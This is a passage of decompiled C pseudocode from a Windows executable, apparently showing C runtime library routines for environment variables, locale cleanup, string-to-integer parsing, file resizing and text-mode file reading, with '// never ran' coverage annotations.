  return -(v1 - dword_5197b4 >> 2);
}


int __cdecl sub_40c03b(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;

  if (a1 == 0) {
    // never ran
    return 0;
  }
  v1 = 0;
  while (*(int *)(a1 + v1 * 4) != 0) {
    // never ran
    v1++;
  }
  v2 = sub_4087ce(v1 + 1, 4);
  if (v2 == 0) {
    // never ran
    sub_402cd7(9);
  }
  if (*(int *)a1 == 0) {
    // never ran
    v3 = v2;
  }
  else {
    // never ran
    v4 = a1 - v2;
    v5 = v2;
    while (true) {
      v6 = sub_40d88c();
      *(int *)v5 = v6;
      v3 = v5 + 4;
      if (*(int *)(v4 + v5 + 4) == 0) {
        break;
      }
      v5 = v3;
    }
  }
  *(int *)v3 = 0;
  return v2;
}


int __cdecl sub_40c09b(int a1, int a2)
{
  unsigned int v1;
  int v2;
  unsigned __int8 v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  int v20;
  int v21;
  int v22;
  int v23;
  int v24;
  unsigned int v25;
  int v26;
  int v27;
  int v28;
  int v29;
  int var_3C [6];

  if (a1 != 0) {
    // never ran
    v1 = *(_DWORD *)a1;
    if (v1 != 0) {
      var_3C[5] = 61;
      var_3C[4] = v1;
      v2 = sub_40896a(v1, 61);
      if (v2 != 0 && v1 != v2) {
        v3 = *(_BYTE *)(v2 + 1);
        v4 = dword_5197b4;
        if (v4 == dword_5197b8) {
          v4 = sub_40c03b(v4);
          dword_5197b4 = v4;
        }
        if (v4 == 0) {
          if (a2 == 0 || dword_5197bc == 0) {
            if (v3 == 0) {
              goto LABEL_40c2d6;
            }
            var_3C[5] = 4;
            v5 = sub_408789(4);
            dword_5197b4 = v5;
            if (v5 == 0) {
              v6 = -1;
              return v6;
            }
            *(int *)v5 = 0;
            if (dword_5197bc == 0) {
              var_3C[5] = 4;
              v7 = sub_408789(4);
              dword_5197bc = v7;
              if (v7 == 0) {
                v6 = -1;
                return v6;
              }
              *(int *)v7 = 0;
            }
          }
          else {
            v8 = sub_409078();
            if (v8 != 0) {
              v9 = sub_402f63();
              *(int *)v9 = 22;
              v6 = -1;
              return v6;
            }
          }
        }
        v10 = dword_5197b4;
        if (v10 == 0) {
          v6 = -1;
          return v6;
        }
        var_3C[5] = v1;
        v11 = sub_40bfe9(v2 - v1, v1);
        if (v11 < 0 || *(int *)v10 == 0) {
          if (v3 == 0) {
            v12 = (int)var_3C + 0x18;
            goto LABEL_40c2c8;
          }
          if (v11 <= -1) {
            v11 = -v11;
          }
          v13 = v11 + 2;
          if (v13 < v11 || (unsigned int)v13 > 0x3ffffffe) {
            v6 = -1;
            return v6;
          }
          var_3C[5] = v13;
          var_3C[4] = 4;
          v14 = dword_5197b4;
          var_3C[3] = v14;
          v15 = sub_408868(v14, 4, v13);
          if (v15 == 0) {
            v6 = -1;
            return v6;
          }
          *(__int64 *)(v15 + v11 * 4) = v1;
          *(int *)a1 = 0;
        }
        else {
          v16 = v10 + v11 * 4;
          v17 = *(int *)v16;
          var_3C[5] = v17;
          sub_403258(v17);
          if (v3 != 0) {
            *(_DWORD *)v16 = v1;
            *(int *)a1 = 0;
            goto LABEL_40c231;
          }
          while (*(int *)v16 != 0) {
            *(int *)v16 = *(int *)(v16 + 4);
            v16 = v10 + v11 * 4 + 4;
            v11++;
          }
          if ((unsigned int)v11 > 0x3ffffffe) {
            goto LABEL_40c231;
          }
          var_3C[5] = 4;
          var_3C[4] = v11;
          v18 = dword_5197b4;
          var_3C[3] = v18;
          v15 = sub_408868(v18, v11, 4);
          if (v15 == 0) {
            goto LABEL_40c231;
          }
        }
        dword_5197b4 = v15;
LABEL_40c231:
        if (a2 == 0) {
          v6 = 0;
        }
        else {
          var_3C[5] = 1;
          var_3C[4] = v1;
          v19 = sub_4081d0(v1);
          v20 = v19 + 2;
          var_3C[4] = v20;
          v21 = sub_4087ce(v20, var_3C[5]);
          if (v21 == 0) {
            v6 = 0;
          }
          else {
            var_3C[5] = v1;
            var_3C[4] = v1;
            v22 = sub_4081d0(v1);
            v23 = v22 + 2;
            var_3C[4] = v23;
            var_3C[3] = v21;
            v24 = sub_408f21(v21, v23, var_3C[5]);
            if (v24 != 0) {
              var_3C[5] = 0;
              var_3C[4] = 0;
              var_3C[3] = 0;
              var_3C[2] = 0;
              v12 = (int)var_3C + 4;
              *(int *)v12 = 0;
              sub_4031f6();
              goto LABEL_40c2c8;
            }
            v25 = (unsigned int)v21 - v1 + (unsigned int)v2;
            *(_BYTE *)v25 = 0;
            v26 = (v3 == 0) - 1 & (int)v25 + 1;
            var_3C[5] = v26;
            var_3C[4] = v21;
            v27 = SetEnvironmentVariableA(v21, v26);
            if (v27 != 0) {
              v6 = 0;
            }
            else {
              v28 = sub_402f63();
              *(int *)v28 = 42;
              v6 = -1;
            }
            var_3C[5] = v21;
            sub_403258(v21);
          }
        }
        if (v3 == 0) {
          var_3C[5] = v1;
          sub_403258(v1);
          *(int *)a1 = 0;
        }
        return v6;
LABEL_40c2c8:
        *(_DWORD *)(v12 - 4) = v1;
        sub_403258(v1);
        *(int *)a1 = 0;
LABEL_40c2d6:
        v6 = 0;
        return v6;
      }
    }
    v9 = sub_402f63();
    *(int *)v9 = 22;
    v6 = -1;
    return v6;
  }
  v29 = sub_402f63();
  *(int *)v29 = 22;
  sub_403248();
  return -1;
}


void __cdecl sub_40c631(int a1)
{

  if (a1 == 0) {
    // never ran
    return;
  }
  sub_403258(*(int *)(a1 + 4));
  sub_403258(*(int *)(a1 + 8));
  sub_403258(*(int *)(a1 + 12));
  sub_403258(*(int *)(a1 + 16));
  sub_403258(*(int *)(a1 + 20));
  sub_403258(*(int *)(a1 + 24));
  sub_403258(*(int *)a1);
  sub_403258(*(int *)(a1 + 32));
  sub_403258(*(int *)(a1 + 36));
  sub_403258(*(int *)(a1 + 40));
  sub_403258(*(int *)(a1 + 44));
  sub_403258(*(int *)(a1 + 48));
  sub_403258(*(int *)(a1 + 52));
  sub_403258(*(int *)(a1 + 28));
  sub_403258(*(int *)(a1 + 56));
  sub_403258(*(int *)(a1 + 60));
  sub_403258(*(int *)(a1 + 64));
  sub_403258(*(int *)(a1 + 68));
  sub_403258(*(int *)(a1 + 72));
  sub_403258(*(int *)(a1 + 76));
  sub_403258(*(int *)(a1 + 80));
  sub_403258(*(int *)(a1 + 84));
  sub_403258(*(int *)(a1 + 88));
  sub_403258(*(int *)(a1 + 92));
  sub_403258(*(int *)(a1 + 96));
  sub_403258(*(int *)(a1 + 100));
  sub_403258(*(int *)(a1 + 104));
  sub_403258(*(int *)(a1 + 108));
  sub_403258(*(int *)(a1 + 112));
  sub_403258(*(int *)(a1 + 116));
  sub_403258(*(int *)(a1 + 120));
  sub_403258(*(int *)(a1 + 124));
  sub_403258(*(int *)(a1 + 128));
  sub_403258(*(int *)(a1 + 132));
  sub_403258(*(int *)(a1 + 136));
  sub_403258(*(int *)(a1 + 140));
  sub_403258(*(int *)(a1 + 144));
  sub_403258(*(int *)(a1 + 148));
  sub_403258(*(int *)(a1 + 152));
  sub_403258(*(int *)(a1 + 156));
  sub_403258(*(int *)(a1 + 160));
  sub_403258(*(int *)(a1 + 164));
  sub_403258(*(int *)(a1 + 168));
  sub_403258(*(int *)(a1 + 188));
  sub_403258(*(int *)(a1 + 192));
  sub_403258(*(int *)(a1 + 196));
  sub_403258(*(int *)(a1 + 200));
  sub_403258(*(int *)(a1 + 204));
  sub_403258(*(int *)(a1 + 208));
  sub_403258(*(int *)(a1 + 184));
  sub_403258(*(int *)(a1 + 216));
  sub_403258(*(int *)(a1 + 220));
  sub_403258(*(int *)(a1 + 224));
  sub_403258(*(int *)(a1 + 228));
  sub_403258(*(int *)(a1 + 232));
  sub_403258(*(int *)(a1 + 236));
  sub_403258(*(int *)(a1 + 212));
  sub_403258(*(int *)(a1 + 240));
  sub_403258(*(int *)(a1 + 244));
  sub_403258(*(int *)(a1 + 248));
  sub_403258(*(int *)(a1 + 252));
  sub_403258(*(int *)(a1 + 256));
  sub_403258(*(int *)(a1 + 260));
  sub_403258(*(int *)(a1 + 264));
  sub_403258(*(int *)(a1 + 268));
  sub_403258(*(int *)(a1 + 272));
  sub_403258(*(int *)(a1 + 276));
  sub_403258(*(int *)(a1 + 280));
  sub_403258(*(int *)(a1 + 284));
  sub_403258(*(int *)(a1 + 288));
  sub_403258(*(int *)(a1 + 292));
  sub_403258(*(int *)(a1 + 296));
  sub_403258(*(int *)(a1 + 300));
  sub_403258(*(int *)(a1 + 304));
  sub_403258(*(int *)(a1 + 308));
  sub_403258(*(int *)(a1 + 312));
  sub_403258(*(int *)(a1 + 316));
  sub_403258(*(int *)(a1 + 320));
  sub_403258(*(int *)(a1 + 324));
  sub_403258(*(int *)(a1 + 328));
  sub_403258(*(int *)(a1 + 332));
  sub_403258(*(int *)(a1 + 336));
  sub_403258(*(int *)(a1 + 340));
  sub_403258(*(int *)(a1 + 344));
  sub_403258(*(int *)(a1 + 348));
  sub_403258(*(int *)(a1 + 352));
  return;
}


void __cdecl sub_40c9a8(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;

  if (a1 == 0) {
    // never ran
    return;
  }
  v1 = *(int *)a1;
  if (v1 != dword_412ed8) {
    // never ran
    sub_403258(v1);
  }
  v2 = *(int *)(a1 + 4);
  if (v2 != dword_412edc) {
    // never ran
    sub_403258(v2);
  }
  v3 = *(int *)(a1 + 8);
  if (v3 != dword_412ee0) {
    // never ran
    sub_403258(v3);
  }
  v4 = *(int *)(a1 + 48);
  if (v4 != dword_412f08) {
    // never ran
    sub_403258(v4);
  }
  v5 = *(int *)(a1 + 52);
  if (v5 == dword_412f0c) {
    // never ran
    return;
  }
  sub_403258(v5);
  return;
}


void __cdecl sub_40ca11(int a1)
{
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  int v6;
  int v7;
  int v8;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;

  if (a1 == 0) {
    // never ran
    return;
  }
  v1 = *(int *)(a1 + 12);
  if (v1 != dword_412ee4) {
    // never ran
    sub_403258(v1);
  }
  v2 = *(int *)(a1 + 16);
  if (v2 != dword_412ee8) {
    // never ran
    sub_403258(v2);
  }
  v3 = *(int *)(a1 + 20);
  if (v3 != dword_412eec) {
    // never ran
    sub_403258(v3);
  }
  v4 = *(int *)(a1 + 24);
  if (v4 != dword_412ef0) {
    // never ran
    sub_403258(v4);
  }
  v5 = *(int *)(a1 + 28);
  if (v5 != dword_412ef4) {
    // never ran
    sub_403258(v5);
  }
  v6 = *(int *)(a1 + 32);
  if (v6 != dword_412ef8) {
    // never ran
    sub_403258(v6);
  }
  v7 = *(int *)(a1 + 36);
  if (v7 != dword_412efc) {
    // never ran
    sub_403258(v7);
  }
  v8 = *(int *)(a1 + 56);
  if (v8 != dword_412f10) {
    // never ran
    sub_403258(v8);
  }
  v9 = *(int *)(a1 + 60);
  if (v9 != dword_412f14) {
    // never ran
    sub_403258(v9);
  }
  v10 = *(int *)(a1 + 64);
  if (v10 != dword_412f18) {
    // never ran
    sub_403258(v10);
  }
  v11 = *(int *)(a1 + 68);
  if (v11 != dword_412f1c) {
    // never ran
    sub_403258(v11);
  }
  v12 = *(int *)(a1 + 72);
  if (v12 != dword_412f20) {
    // never ran
    sub_403258(v12);
  }
  v13 = *(int *)(a1 + 76);
  if (v13 == dword_412f24) {
    // never ran
    return;
  }
  sub_403258(v13);
  return;
}


int __cdecl sub_40cb0f(int a1, int a2, int a3, int a4, unsigned int a5)
{
  typedef struct {
    int f_0;
    unsigned __int8 unknown_4[4];
    int f_8;
    unsigned __int8 f_c;
    unsigned __int8 unknown_d[7];
    int f_14;
    int f_18;
  } LocalFrame;
  int v1;
  int v2;
  unsigned __int8 v3;
  int v4;
  int v5;
  int v6;
  unsigned __int8 v7;
  unsigned __int8 v8;
  unsigned int v9;
  int v10;
  int v11;
  unsigned int v12;
  unsigned int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int v19;
  LocalFrame frame;

  sub_403bbb(&frame, 0, a1);
  if (a3 != 0) {
    // never ran
    *(int *)a3 = a2;
  }
  if (a2 != 0 && (a4 == 0 || a4 > 1 && a4 < 37)) {
    // never ran
    frame.f_18 = 0;
    v1 = frame.f_0;
    v2 = a2 + 1;
    while (true) {
      v3 = *(_BYTE *)(v2 - 1);
      if (*(int *)(v1 + 172) < 2) {
        v4 = (unsigned __int16)(*(_WORD *)(*(int *)(v1 + 200) + (unsigned int)*(_BYTE *)(v2 - 1) * 2) & 8);
      }
      else {
        v4 = sub_40d8de((unsigned int)*(_BYTE *)(v2 - 1), 8,&frame);
        v1 = frame.f_0;
      }
      if (v4 == 0) {
        break;
      }
      v2++;
    }
    if (v3 != '-') {
      if (v3 != '+') {
        goto LABEL_40cbc3;
      }
    }
    else {
      a5 |= 2;
    }
    v3 = *(_BYTE *)v2;
    v2++;
LABEL_40cbc3:
    if (a4 < 0 || (a4 == 1 || a4 > 36)) {
      if (a3 != 0) {
        *(int *)a3 = a2;
      }
      if (frame.f_c != 0) {
        v5 = frame.f_8 + 112;
        *(int *)v5 &= 0xfffffffdU;
      }
      v6 = 0;
    }
    else {
      if (a4 != 0) {
        if (a4 != 16 || v3 != '0') {
          goto LABEL_40cc28;
        }
      }
      else {
        if (v3 != '0') {
          a4 = 10;
          goto LABEL_40cc28;
        }
        v7 = *(_BYTE *)v2;
        if (v7 != 'x' && v7 != 'X') {
          a4 = 8;
          goto LABEL_40cc28;
        }
        a4 = 16;
      }
      v8 = *(_BYTE *)v2;
      if (v8 == 'x' || v8 == 'X') {
        v3 = *(_BYTE *)(v2 + 1);
        v2 += 2;
      }
LABEL_40cc28:
      v9 = 0xffffffffU / (unsigned int)a4;
      v10 = *(int *)(v1 + 200);
      frame.f_14 = 0xffffffffU % (unsigned int)a4;
      while (true) {
        if ((unsigned __int16)(*(_WORD *)(v10 + (unsigned int)v3 * 2) & 4) == 0) {
          if ((unsigned __int16)(*(_WORD *)(v10 + (unsigned int)v3 * 2) & 0x103) == 0) {
            break;
          }
          v11 = (char)v3;
          if (v3 >= 'a' && v3 <= 'z') {
            v11 -= 32;
          }
          v12 = v11 - 55;
        }
        else {
          v12 = (int)(char)v3 - 48;
        }
        if ((unsigned int)a4 <= v12) {
          goto LABEL_40cc87;
        }
        a5 |= 8;
        v13 = (unsigned int)frame.f_18;
        if (v13 < v9 || v13 == v9 && v12 <= (unsigned int)frame.f_14) {
          frame.f_18 = frame.f_18 * a4 + v12;
        }
        else {
          a5 |= 4;
          if (a3 == 0) {
            goto LABEL_40cc87;
          }
        }
        v3 = *(_BYTE *)v2;
        v2++;
      }
LABEL_40cc87:
      v14 = v2 - 1;
      if ((a5 & 8) != 0) {
        if ((a5 & 4) == 0) {
          if ((a5 & 1) != 0) {
            goto LABEL_40ccf9;
          }
          v15 = (int)a5 & 2;
          if ((v15 == 0 || (unsigned int)frame.f_18 < 0x80000001U) && (v15 != 0 || (unsigned int)frame.f_18 < 0x80000000U)) {
            goto LABEL_40ccf9;
          }
        }
        v16 = sub_402f63();
        *(int *)v16 = 34;
        if ((a5 & 1) == 0) {
          frame.f_18 = (unsigned int)((a5 & 2) != 0) + 0x7fffffff;
        }
        else {
          frame.f_18 = -1;
        }
      }
      else {
        if (a3 != 0) {
          v14 = a2;
        }
        frame.f_18 = 0;
      }
LABEL_40ccf9:
      if (a3 != 0) {
        *(int *)a3 = v14;
      }
      if ((a5 & 2) != 0) {
        frame.f_18 = -frame.f_18;
      }
      if (frame.f_c != 0) {
        v17 = frame.f_8 + 112;
        *(int *)v17 &= 0xfffffffdU;
      }
      v6 = frame.f_18;
    }
    return v6;
  }
  v18 = sub_402f63();
  *(int *)v18 = 22;
  sub_403248();
  if (frame.f_c != 0) {
    // never ran
    v19 = frame.f_8 + 112;
    *(int *)v19 &= 0xfffffffdU;
  }
  return 0;
}


int __cdecl sub_40cd3a(int a1, int a2, int a3)
{
  int v1;

  if (dword_51a1e4 != 0) {
    // never ran
    v1 = 0;
  }
  else {
    // never ran
    v1 = (int)&off_412e34;
  }
  return sub_40cb0f(v1, a1, a2, a3, 0);
}


int __cdecl sub_40cd65(int a1, unsigned int a2, int a3)
{
  __int64 v1;
  __int64 v2;
  unsigned int v3;
  int v4;
  int v5;
  int v6;
  unsigned __int8 v7;
  int heap;
  int v9;
  int v10;
  int v11;
  int v12;
  int v13;
  int v14;
  int v15;
  int v16;
  int v17;
  int v18;
  int heap2;
  unsigned int v20;
  int v21;
  int v22;
  int v23;
  int v24;
  __int64 v25;
  int v26;
  int v27;
  int v28;
  int v29;
  int v30;
  int error_code;
  __int64 v32;
  int v33;

  v1 = sub_40ab97(a1, 0, 0, 1);
  if (((int)v1 & (int)((unsigned __int64)v1 >> 32)) != -1) {
    // never ran
    v2 = sub_40ab97(a1, 0, 0, 2);
    if (((int)v2 & (int)((unsigned __int64)v2 >> 32)) != -1) {
      v3 = a2 - (unsigned int)v2;
      v4 = (unsigned int)(a2 < (unsigned int)v2);
      v5 = a3 - (int)((unsigned __int64)v2 >> 32);
      v6 = v5 - v4;
      v7 = v6 < 0;
      if (!v7 && (v6 != 0 && v7 == (unsigned __int8)(SBORROW4(a3,(int)((unsigned __int64)v2 >> 32)) != SBORROW4(v5, v4)) || v3 != 0)) {
        heap = GetProcessHeap();
        v9 = HeapAlloc(heap, 8, 4096);
        if (v9 != 0) {
          v10 = sub_40d547(a1, 32768);
          while (true) {
            if (v6 < 0 || v6 < 1 && v3 < 4096) {
              v11 = v3;
            }
            else {
              v11 = 4096;
            }
            v12 = sub_405116(a1, v9, v11);
            if (v12 == -1) {
              break;
            }
            v13 = v12 >> 31;
            v14 = (int)v3 - v12;
            v15 = (unsigned int)(v3 < (unsigned int)v12);
            v16 = v6 - v13;
            v17 = v16 - v15;
            if (v17 >= 0 && (v17 != 0 && (unsigned __int8)(v17 < 0) == (unsigned __int8)(SBORROW4(v6, v13) != SBORROW4(v16, v15)) || v14 != 0)) {
              v6 = v17;
              v3 = v14;
              continue;
            }
            v18 = 0;
LABEL_40ce3f:
            sub_40d547(a1, v10);
            heap2 = GetProcessHeap();
            HeapFree(heap2, 0, v9);
            v20 = v18;
            goto LABEL_40ceeb;
          }
          v21 = sub_402f76();
          if (*(int *)v21 == 5) {
            v22 = sub_402f63();
            *(int *)v22 = 13;
          }
          v18 = -1;
          goto LABEL_40ce3f;
        }
        v23 = sub_402f63();
        *(int *)v23 = 12;
        v24 = sub_402f63();
        return *(int *)v24;
      }
      if (v6 > 0) {
        goto LABEL_40cef7;
      }
      if (v6 >= 0) {
        goto LABEL_40cef7;
      }
      v25 = sub_40ab97(a1, a2, a3, 0);
      if (((int)v25 & (int)((unsigned __int64)v25 >> 32)) == -1) {
        v24 = sub_402f63();
        return *(int *)v24;
      }
      v26 = sub_40b002(a1);
      v27 = SetEndOfFile(v26);
      v18 = (v27 != 0) - 1;
      v20 = (unsigned int)(v18 >> 31);
      v28 = v18 & (int)v20;
      if (v28 != -1) {
        goto LABEL_40cef7;
      }
      v29 = sub_402f63();
      *(int *)v29 = 13;
      v30 = sub_402f76();
      error_code = GetLastError();
      *(int *)v30 = error_code;
LABEL_40ceeb:
      if ((v18 & v20) == -1) {
        v24 = sub_402f63();
        return *(int *)v24;
      }
LABEL_40cef7:
      v32 = sub_40ab97(a1,(int)v1,(int)((unsigned __int64)v1 >> 32), 0);
      v33 = (int)v32 & (int)((unsigned __int64)v32 >> 32);
      if (v33 != -1) {
        return 0;
      }
    }
  }
  v24 = sub_402f63();
  return *(int *)v24;
}


int __cdecl sub_40cf1b(int a1, int a2, unsigned int a3)
{
  typedef struct {
    unsigned __int16 f_0;
    unsigned __int8 unknown_2[4];
    unsigned __int8 f_6;
  } LocalFrame;
  int v1;
  int v2;
  int v3;
  int v4;
  int v5;
  unsigned __int8 v6;
  int v7;
  unsigned __int8 v8;
  unsigned int v9;
  int v10;
  int v11;
  int v12;
  __int64 v13;
  int v14;
  int v15;
  unsigned __int8 v16;
  int v17;
  unsigned __int8 v18;
  int v19;
  unsigned __int8 v20;
  int v21;
  int v22;
  unsigned __int8 v23;
  unsigned __int8 v24;
  int v25;
  int v26;
  int v27;
  int v28;
  int v29;
  unsigned int v30;
  unsigned int v31;
  int v32;
  int v33;
  unsigned __int16 v34;
  int v35;
  int v36;
  int error_code;
  unsigned __int16 v38;
  unsigned int v39;
  unsigned int v40;
  int v41;
  int v42;
  unsigned __int8 v43;
  int v44;
  int v45;
  int error_code2;
  int v47;
  int v48;
  int v49;
  unsigned __int8 v50;
  char v51;
  int v52;
  int v53;
  int v54;
  int v55;
  int v56;
  int v57;
  int length;
  int v59;
  int error_code3;
  int v61;
  int v62;
  int v63;
  int v64;
  int v65;
  int v66;
  int v67;
  int v68;
  int v69;
  int var_1C_1 [4];
  LocalFrame frame;
  unsigned __int8 var_5;

  var_1C_1[1] = -2;
  if (a1 != -2) {
    // never ran
    if (a1 < 0 || (*(_DWORD *)&dword_51a1f4) <= (unsigned int)a1) {
      v1 = sub_402f76();
      *(int *)v1 = 0;
      v2 = sub_402f63();
      *(int *)v2 = 9;
      sub_403248();
    }
    else {
      v3 = (a1 >> 5) * 4 + (int)&dword_51a200;
      v4 = *(int *)v3;
      v5 = (a1 & 0x1f) << 6;
      v6 = *(_BYTE *)(v4 + v5 + 4);
      if ((unsigned __int8)(v6 & 1) != 0) {
        if (a3 <= 0x7fffffff) {
          var_1C_1[3] = 0;
          if (a3 == 0 || (unsigned __int8)(v6 & 2) != 0) {
            v7 = 0;
            return v7;
          }
          if (a2 != 0) {
            v8 = (unsigned __int8)((char)(*(char *)(v4 + v5 + 36) * 2) >> 1);
            frame.f_6 = v8;
            if (v8 == 1) {
              if ((a3 & 1) != 0) {
                goto LABEL_40d008;
              }
              v9 = a3 >> 1;
              if (v9 < 4) {
                v9 = 4;
              }
              v10 = sub_408789(v9);
              var_1C_1[2] = v10;
              if (v10 == 0) {
                v11 = sub_402f63();
                *(int *)v11 = 12;
                v12 = sub_402f76();
                *(int *)v12 = 8;
                goto LABEL_40d057;
              }
              v13 = sub_40ab97(a1, 0, 0, 1);
              *(__int64 *)(v5 + *(int *)v3 + 40) = v13;
            }
            else {
              if (v8 != 2) {
                v9 = a3;
              }
              else {
                if ((a3 & 1) != 0) {
                  goto LABEL_40d008;
                }
                v9 = a3 & 0xfffffffeU;
              }
              var_1C_1[2] = a2;
              v10 = a2;
            }
            v14 = *(int *)v3 + v5;
            if ((unsigned __int8)(*(_BYTE *)(v14 + 4) & 0x48) == 0) {
              v15 = v10;
            }
            else {
              v16 = *(_BYTE *)(v14 + 5);
              if (v16 == 10 || v9 == 0) {
                v15 = v10;
              }
              else {
                v17 = (int)v9 - 1;
                v18 = frame.f_6;
                *(_BYTE *)v10 = v16;
                v19 = *(int *)v3;
                v15 = v10 + 1;
                var_1C_1[3] = 1;
                *(_BYTE *)(v5 + v19 + 5) = 10;
                if (v18 == 0) {
                  v9 = v17;
                }
                else {
                  v20 = *(_BYTE *)(v5 + *(int *)v3 + 37);
                  if (v20 == 10 || v17 == 0) {
                    v9 = v17;
                  }
                  else {
                    *(_BYTE *)v15 = v20;
                    v21 = *(int *)v3;
                    v15 = v10 + 2;
                    v22 = (int)v9 - 2;
                    v23 = frame.f_6;
                    var_1C_1[3] = 2;
                    *(_BYTE *)(v5 + v21 + 37) = 10;
                    if (v23 != 1) {
                      v9 = v22;
                    }
                    else {
                      v24 = *(_BYTE *)(v5 + *(int *)v3 + 38);
                      if (v24 == 10 || v22 == 0) {
                        v9 = v22;
                      }
                      else {
                        *(_BYTE *)v15 = v24;
                        v25 = *(int *)v3;
                        var_1C_1[3] = 3;
                        *(_BYTE *)(v5 + v25 + 38) = 10;
                        v9 -= 3;
                        v15 = v10 + 3;
                      }
                    }
                  }
                }
              }
            }
            v26 = ReadFile(*(int *)(v5 + *(int *)v3), v15, v9, var_1C_1, 0);
            if (v26 != 0) {
              v27 = var_1C_1[0];
              if (v27 >= 0 && v9 >= (unsigned int)v27) {
                v28 = *(int *)v3;
                var_1C_1[3] += v27;
                v29 = v5 + v28 + 4;
                if (*(char *)v29 > -1) {
                  goto LABEL_40d327;
                }
                if (frame.f_6 == 2) {
                  if (v27 == 0 || *(_WORD *)v10 != 10) {
                    *(_BYTE *)v29 &= 251;
                  }
                  else {
                    *(_BYTE *)v29 |= 4;
                  }
                  v30 = (unsigned int)var_1C_1[2];
                  v31 = (unsigned int)var_1C_1[3] + v30;
                  var_1C_1[3] = v31;
                  if (v31 > v30) {
                    v32 = v30;
                    while (true) {
                      if (*(_WORD *)v30 == 26) {
                        v33 = v5 + *(int *)v3 + 4;
                        if ((unsigned __int8)(*(_BYTE *)v33 & 0x40) != 0) {
                          *(_WORD *)v32 = *(_WORD *)v30;
                          v30 = v32 + 2;
                          break;
                        }
                        *(_BYTE *)v33 |= 2;
                        v30 = v32;
                        break;
                      }
                      v34 = *(_WORD *)v30;
                      if (v34 == 13) {
                        v35 = (int)v30 + 2;
                        if ((unsigned int)var_1C_1[3] - 2 <= v30) {
                          v36 = ReadFile(*(int *)(v5 + *(int *)v3),&frame, 2, var_1C_1, 0);
                          if (v36 == 0) {
                            error_code = GetLastError();
                            if (error_code != 0) {
                              goto LABEL_40d45a;
                            }
                          }
                          if (var_1C_1[0] != 0) {
                            if ((unsigned __int8)(*(_BYTE *)(v5 + *(int *)v3 + 4) & 0x48) != 0) {
                              if (frame.f_0 == 10) {
                                goto LABEL_40d3c7;
                              }
                              *(_WORD *)v32 = 13;
                              *(_BYTE *)(v5 + *(int *)v3 + 5) = (unsigned __int8)frame.f_0;
                              *(_BYTE *)(v5 + *(int *)v3 + 37) = *(_BYTE *)((int)&frame + 1);
                              *(_BYTE *)(v5 + *(int *)v3 + 38) = 10;
                              goto LABEL_40d460;
                            }
                            if (v32 == var_1C_1[2] && frame.f_0 == 10) {
                              goto LABEL_40d3c7;
                            }
                            sub_40ab97(a1,-2,-1, 1);
                            if (frame.f_0 == 10) {
                              v30 = v35;
                              goto LABEL_40d463;
                            }
                          }
                        }
                        else if (*(_WORD *)v35 == 10) {
                          v35 = v30 + 4;
                          goto LABEL_40d3c7;
                        }
LABEL_40d45a:
                        v38 = 13;
                        goto LABEL_40d45c;
LABEL_40d3c7:
                        v38 = 10;
LABEL_40d45c:
                        *(_WORD *)v32 = v38;
LABEL_40d460:
                        v30 = v35;
                      }
                      else {
                        *(_WORD *)v32 = v34;
                        v30 += 2;
                      }
                      v32 += 2;
LABEL_40d463:
                      if (v30 >= (unsigned int)var_1C_1[3]) {
                        v30 = v32;
                        break;
                      }
                    }
                  }
                  var_1C_1[3] = v30 - var_1C_1[2];
                  goto LABEL_40d327;
                }
                if (v27 == 0 || *(_BYTE *)v10 != 10) {
                  *(_BYTE *)v29 &= 251;
                }
                else {
                  *(_BYTE *)v29 |= 4;
                }
                v39 = (unsigned int)var_1C_1[2];
                v40 = (unsigned int)var_1C_1[3] + v39;
                var_1C_1[3] = v40;
                if (v40 > v39) {
                  v41 = v39;
                  while (true) {
                    if (*(_BYTE *)v39 == 26) {
                      v42 = v5 + *(int *)v3 + 4;
                      if ((unsigned __int8)(*(_BYTE *)v42 & 0x40) != 0) {
                        *(_BYTE *)v41 = *(_BYTE *)v39;
                        v39 = v41 + 1;
                        break;
                      }
                      *(_BYTE *)v42 |= 2;
                      v39 = v41;
                      break;
                    }
                    v43 = *(_BYTE *)v39;
                    if (v43 == 13) {
                      v44 = (int)v39 + 1;
                      if ((unsigned int)var_1C_1[3] - 1 <= v39) {
                        v45 = ReadFile(*(int *)(v5 + *(int *)v3),&var_5, 1, var_1C_1, 0);
                        if (v45 == 0) {
                          error_code2 = GetLastError();
                          if (error_code2 != 0) {
                            goto LABEL_40d21e;
                          }
                        }
                        if (var_1C_1[0] != 0) {
                          if ((unsigned __int8)(*(_BYTE *)(v5 + *(int *)v3 + 4) & 0x48) != 0) {
                            if (var_5 == 10) {
                              goto LABEL_40d1a7;
                            }
                            *(_BYTE *)v41 = 13;
                            *(_BYTE *)(v5 + *(int *)v3 + 5) = var_5;
                            goto LABEL_40d221;
                          }
                          if (v41 == var_1C_1[2] && var_5 == 10) {
                            goto LABEL_40d1a7;
                          }
                          sub_40ab97(a1,-1,-1, 1);
                          if (var_5 == 10) {
                            v39 = v44;
                            goto LABEL_40d222;
                          }
                        }
                      }
                      else if (*(_BYTE *)v44 == 10) {
                        v44 = v39 + 2;
                        goto LABEL_40d1a7;
                      }
LABEL_40d21e:
                      *(_BYTE *)v41 = 13;
                      goto LABEL_40d221;
LABEL_40d1a7:
                      *(_BYTE *)v41 = 10;
LABEL_40d221:
                      v39 = v44;
                    }
                    else {
                      *(_BYTE *)v41 = v43;
                      v39++;
                    }
                    v41++;
LABEL_40d222:
                    if (v39 >= (unsigned int)var_1C_1[3]) {
                      v39 = v41;
                      break;
                    }
                  }
                }
                v47 = (int)v39 - var_1C_1[2];
                var_1C_1[3] = v47;
                if (frame.f_6 != 1 || v47 == 0) {
                  goto LABEL_40d327;
                }
                if (*(char *)(v39 - 1) < 0) {
                  v48 = 1;
                  while (true) {
                    v49 = (int)v39 - v48;
                    if (*(_BYTE *)(*(_BYTE *)v49 + (int)&byte_412f38) != 0 || (v48 >= 5 || (unsigned int)var_1C_1[2] > v39 - (unsigned int)v48)) {
                      break;
                    }
                    v48++;
                  }
                  v50 = *(_BYTE *)v49;
                  v51 = *(char *)(v50 + (int)&byte_412f38);
                  if (v51 == 0) {
                    v52 = sub_402f63();
                    *(int *)v52 = 42;
                    goto LABEL_40d323;
                  }
